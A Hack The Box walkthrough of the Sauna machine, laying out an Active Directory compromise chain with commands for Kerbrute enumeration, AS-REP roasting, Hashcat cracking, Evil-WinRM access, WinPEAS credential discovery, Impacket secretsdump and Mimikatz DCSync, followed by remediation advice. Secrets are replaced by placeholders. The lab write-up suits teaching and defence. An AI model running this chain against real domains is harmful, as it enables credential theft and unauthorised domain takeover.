# Sauna — Hack The Box Walkthrough

A walkthrough of the **Sauna** machine on Hack The Box, covering Windows Active Directory reconnaissance, web enumeration, username discovery, AS-REP roasting, offline password recovery, WinRM access, credential discovery through WinPEAS, and domain compromise through DCSync.

The initial Nmap scan identifies a Windows domain controller in the `EGOTISTICAL-BANK.LOCAL` domain. Web enumeration on port 80 reveals the bank website and a team page containing employee names. These names are used to build a username candidate list. Kerbrute confirms `fsmith` as a valid domain account.

The `fsmith` account is vulnerable to AS-REP roasting. Its Kerberos AS-REP response can be requested without pre-authentication and tested offline. After recovering the lab password, WinRM access is obtained as `EGOTISTICALBANK\fsmith`. WinPEAS then reveals an AutoLogon configuration containing credentials for the `svc_loanmgr` service account. With this account, the walkthrough uses Impacket's secrets-dumping functionality to retrieve domain credential material. The final stage demonstrates DCSync with Mimikatz and uses the recovered Administrator credential material to obtain administrative access.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, passwords, hashes, tickets and flags are lab-specific. Passwords, hashes and flag values are represented by placeholders and should never be committed to a public repository.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Sauna |
| Operating System | Windows Server 2019 |
| Domain | `EGOTISTICAL-BANK.LOCAL` |
| Domain Controller | `SAUNA.EGOTISTICAL-BANK.LOCAL` |
| Initial Enumeration | Nmap, Gobuster, website inspection |
| Initial Access | AS-REP roasting |
| Initial User | `fsmith` |
| Credential Discovery | WinPEAS AutoLogon enumeration |
| Privilege Escalation | DCSync / domain credential extraction |
| Tools | Nmap, Gobuster, Kerbrute, Impacket, Hashcat, Evil-WinRM, WinPEAS, Mimikatz |
| Final Access | Domain Administrator |

## Scope

The assessment covers network and service discovery, web directory enumeration, employee-name collection, username pattern identification, Kerberos user enumeration, AS-REP roasting, offline password recovery, WinRM access, Windows privilege enumeration, AutoLogon credential discovery, service-account access, domain credential extraction, DCSync and final administrative access.

## Objectives

- Identify the domain controller and exposed services.
- Enumerate the website and collect employee names.
- Identify valid domain usernames with Kerbrute.
- Find accounts that do not require Kerberos pre-authentication.
- Retrieve and crack the AS-REP response for `fsmith`.
- Establish WinRM access as `fsmith`.
- Enumerate local configuration and credentials with WinPEAS.
- Identify the AutoLogon credentials for `svc_loanmgr`.
- Authenticate as the service account.
- Extract domain credential material using Impacket.
- Demonstrate DCSync with Mimikatz.
- Obtain Administrator access and retrieve the root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `Kerbrute` · `Kerberos` · `AS-REP Roasting` · `Hashcat` · `Impacket` · `Evil-WinRM` · `PowerShell` · `WinPEAS` · `AutoLogon Credentials` · `Mimikatz` · `DCSync`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Web enumeration on port 80
        |
        v
Collect employee names from team page
        |
        v
Build username candidates and run Kerbrute
        |
        v
Identify valid user: fsmith
        |
        v
AS-REP roasting
        |
        v
Offline password recovery
        |
        v
WinRM access as fsmith
        |
        v
Run WinPEAS
        |
        v
Discover AutoLogon credentials for svc_loanmgr
        |
        v
WinRM access as svc_loanmgr
        |
        v
Impacket secretsdump / domain credential extraction
        |
        v
Mimikatz DCSync
        |
        v
Administrator credential material
        |
        v
Administrator access and root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The scan identifies a Windows Server host exposing several Active Directory services, including DNS, Kerberos, LDAP, SMB and other Windows services. The domain information points to `EGOTISTICAL-BANK.LOCAL`.

![Sauna evidence 01 — Nmap service and version scan](assets/sauna-stage-01.png)

### 2. Web Directory Enumeration

Enumerate the web server on port 80 for additional paths and files:

```bash
gobuster dir \
  -u http://<TARGET_IP>/ \
  -w /usr/share/wordlists/dirb/common.txt
```

The source screenshot shows the directory enumeration results. Browse the discovered website and inspect its public content for information that may support domain username discovery.

![Sauna evidence 02 — Gobuster web enumeration](assets/sauna-stage-02.png)

### 3. Collect Potential Usernames from the Website

The bank website includes a **Meet The Team** section containing employee names. These names can be used to build username candidates based on common Active Directory naming conventions.

The screenshot shows the employee names presented on the site, including Fergus Smith. The walkthrough uses the names to generate likely username formats.

![Sauna evidence 03 — Employee names on the bank website](assets/sauna-stage-03.png)

### 4. Enumerate Valid Domain Users with Kerbrute

Prepare a username candidate list from the employee names and test it against the domain controller with Kerbrute:

```bash
./kerbrute_linux userenum \
  -d EGOTISTICAL-BANK.LOCAL \
  user_enum.txt \
  --dc <TARGET_IP>
```

The screenshot shows Kerbrute identifying `fsmith` as a valid username. This confirms the username pattern and provides an account for further Kerberos testing.

![Sauna evidence 04 — Kerbrute username enumeration](assets/sauna-stage-04.png)

## Initial Access — AS-REP Roasting

### 5. Request AS-REP Hash Material

Check whether the identified account does not require Kerberos pre-authentication. In an authorised lab, Impacket's GetNPUsers can request AS-REP material for accounts configured with this property.

```bash
impacket-GetNPUsers \
  'EGOTISTICAL-BANK.LOCAL/' \
  -usersfile user_enum.txt \
  -dc-ip <TARGET_IP> \
  -format hashcat \
  -outputfile asrep_hashes.txt
```

The source screenshot shows the AS-REP roasting stage and the resulting hash material. The captured hash is sensitive and is not reproduced in this README.

![Sauna evidence 05 — AS-REP roasting output](assets/sauna-stage-05.png)

### 6. Crack the AS-REP Hash Offline

Test the captured AS-REP hash against an appropriate password list using Hashcat. The exact mode depends on the Kerberos hash format; the source walkthrough uses the AS-REP etype 23 format.

```bash
hashcat -m 18200 asrep_hashes.txt <WORDLIST>
```

The screenshot shows Hashcat processing the captured ticket material. The recovered password is intentionally omitted.

![Sauna evidence 06 — Hashcat AS-REP password recovery](assets/sauna-stage-06.png)

### 7. Review the Recovered Credential Result

The next screenshot records the result of the offline password-recovery step. Keep recovered credentials private and do not include them in a public repository.

![Sauna evidence 07 — AS-REP recovery result](assets/sauna-stage-07.png)

### 8. Establish WinRM Access as fsmith

Use the recovered lab credential to authenticate to WinRM:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'fsmith' \
  -p '<FSMITH_PASSWORD>'
```

Verify the current identity:

```powershell
whoami
```

The screenshot confirms an interactive session as `EGOTISTICALBANK\fsmith`.

![Sauna evidence 08 — Evil-WinRM session as fsmith](assets/sauna-stage-08.png)

### 9. Retrieve the User Flag

Navigate to the user's Desktop and read the flag:

```powershell
cd C:\Users\FSmith\Desktop
dir
type user.txt
```

The screenshot confirms the presence and retrieval of `user.txt`. The flag value is omitted from this README.

![Sauna evidence 09 — User flag retrieval](assets/sauna-stage-09.png)

## Credential Discovery and Service Account Access

### 10. Run WinPEAS

Upload WinPEAS to the target and execute it to enumerate local privilege escalation opportunities and sensitive configuration.

```powershell
upload winpeas.exe
.\winpeas.exe
```

The source screenshot shows WinPEAS running under the `fsmith` session. Review the output for stored credentials, AutoLogon configuration, service permissions and other security weaknesses.

![Sauna evidence 10 — WinPEAS enumeration](assets/sauna-stage-10.png)

### 11. Identify AutoLogon Credentials

WinPEAS reports AutoLogon credentials in the Windows configuration. The screenshot highlights:

- `DefaultDomainName`: `EGOTISTICALBANK`
- `DefaultUserName`: `EGOTISTICALBANK\svc_loanmgr`
- `DefaultPassword`: displayed in the original evidence

The password is deliberately redacted here. AutoLogon credentials should be treated as sensitive secrets because they can provide direct access to the configured account.

![Sauna evidence 11 — WinPEAS AutoLogon credential discovery](assets/sauna-stage-11.png)

### 12. Authenticate as svc_loanmgr

Use the recovered lab credential to establish a new WinRM session as `svc_loanmgr`:

```bash
evil-winrm -i <TARGET_IP> \
  -u 'svc_loanmgr' \
  -p '<SVC_LOANMGR_PASSWORD>'
```

Verify the identity:

```powershell
whoami
```

The screenshot shows successful access using the service account.

![Sauna evidence 12 — WinRM access as svc_loanmgr](assets/sauna-stage-12.png)

### 13. Confirm the Service Account Context

Enumerate the local user directories and confirm the available profiles:

```powershell
Get-ChildItem C:\Users
```

The screenshot shows the `svc_loanmgr` profile alongside the standard Windows user directories. This confirms the service account's local profile and provides context for the next credential-enumeration stage.

![Sauna evidence 13 — Local user profile enumeration](assets/sauna-stage-13.png)

## Domain Credential Extraction

### 14. Prepare Domain Credential Enumeration

The walkthrough proceeds with domain credential extraction using the service-account context. The screenshot shows the Evil-WinRM session and the preparation for the next step.

WinPEAS did not reveal another useful local privilege escalation path at this stage. Since valid credentials are available for the service account, the walkthrough pivots to authorised domain credential enumeration.

![Sauna evidence 14 — Service account session and credential enumeration preparation](assets/sauna-stage-14.png)

### 15. Use Impacket secretsdump

The source walkthrough uses Impacket's `secretsdump` against the domain controller with the `svc_loanmgr` credentials. This stage attempts to retrieve domain credential material using the account's available directory replication rights.

Example command structure:

```bash
impacket-secretsdump \
  'EGOTISTICAL-BANK.LOCAL/svc_loanmgr:<SVC_LOANMGR_PASSWORD>' \
  @<TARGET_IP>
```

The screenshot shows the resulting credential and hash output. All recovered hashes, secrets and Kerberos keys are omitted from this README.

![Sauna evidence 15 — Impacket domain credential extraction](assets/sauna-stage-15.png)

### 16. Demonstrate DCSync with Mimikatz

The final credential extraction stage uses Mimikatz DCSync to request domain replication data for the Administrator account. The source screenshot shows the command and the resulting account credential information.

The operation requires directory replication permissions such as `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All`. In this lab, the service-account context has sufficient rights to perform the demonstrated operation.

Do not publish the resulting NTLM hashes or Kerberos key material.

![Sauna evidence 16 — Mimikatz DCSync against the Administrator account](assets/sauna-stage-16.png)

### 17. Retrieve the Root Flag

Use the recovered lab Administrator credential material to establish an administrative session. The final screenshot shows the Administrator Desktop and retrieval of `root.txt`.

The flag value is intentionally omitted.

![Sauna evidence 17 — Administrator access and root flag retrieval](assets/sauna-stage-17.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Website exposes employee names | Low | Supports username discovery and targeted enumeration |
| `fsmith` does not require Kerberos pre-authentication | High | Enables AS-REP hash retrieval for offline password attacks |
| Weak `fsmith` password is recoverable offline | High | Provides initial domain access |
| AutoLogon configuration exposes `svc_loanmgr` credentials | Critical | Allows authentication as a service account |
| `svc_loanmgr` has domain replication privileges | Critical | Enables DCSync and extraction of domain credential material |
| Administrator credential material is recoverable | Critical | Leads to domain-level administrative compromise |

## Remediation Recommendations

- Avoid exposing unnecessary employee information on public-facing websites, or ensure username patterns cannot be trivially derived from it.
- Disable Kerberos pre-authentication exceptions unless there is a documented requirement.
- Enforce long, unique passwords for all domain accounts and service accounts.
- Monitor for AS-REP roasting activity and unusual Kerberos requests.
- Do not store reusable service-account passwords in Windows AutoLogon registry settings.
- Use Group Managed Service Accounts (gMSAs) where appropriate.
- Restrict access to registry locations containing AutoLogon configuration.
- Apply least privilege to service accounts.
- Audit accounts with `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` permissions.
- Ensure only authorised domain controllers and tightly controlled administrative principals can perform directory replication.
- Monitor DCSync-related directory replication requests from non-domain-controller systems.
- Rotate exposed service-account and domain credentials after suspected compromise.
- Use privileged access workstations and separate administrative accounts.
- Monitor Windows authentication, PowerShell execution and credential access activity.
- Review domain ACLs and replication permissions regularly.

## References

- [Hack The Box](https://www.hackthebox.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Kerbrute](https://github.com/ropnop/kerbrute)
- [Impacket](https://github.com/fortra/impacket)
- [Hashcat](https://hashcat.net/hashcat/)
- [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
- [WinPEAS](https://github.com/peass-ng/PEASS-ng/tree/master/winPEAS)
- [Mimikatz](https://github.com/ParrotSec/mimikatz)
- [Microsoft — Kerberos Authentication](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-authentication-overview)
- [Microsoft — Group Managed Service Accounts](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-managed-service-accounts/group-managed-service-accounts-overview)

---

*All 17 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and preserve their original DOCX order: Nmap scan; Gobuster enumeration; employee/team page; Kerbrute username enumeration; AS-REP roasting; Hashcat processing and recovery evidence; WinRM access as fsmith; user flag; WinPEAS enumeration; AutoLogon credentials; svc_loanmgr access; user-profile enumeration; service-account session; Impacket credential extraction; Mimikatz DCSync; and root-flag retrieval. Passwords, hashes, Kerberos keys and flag values are not reproduced in this README.*
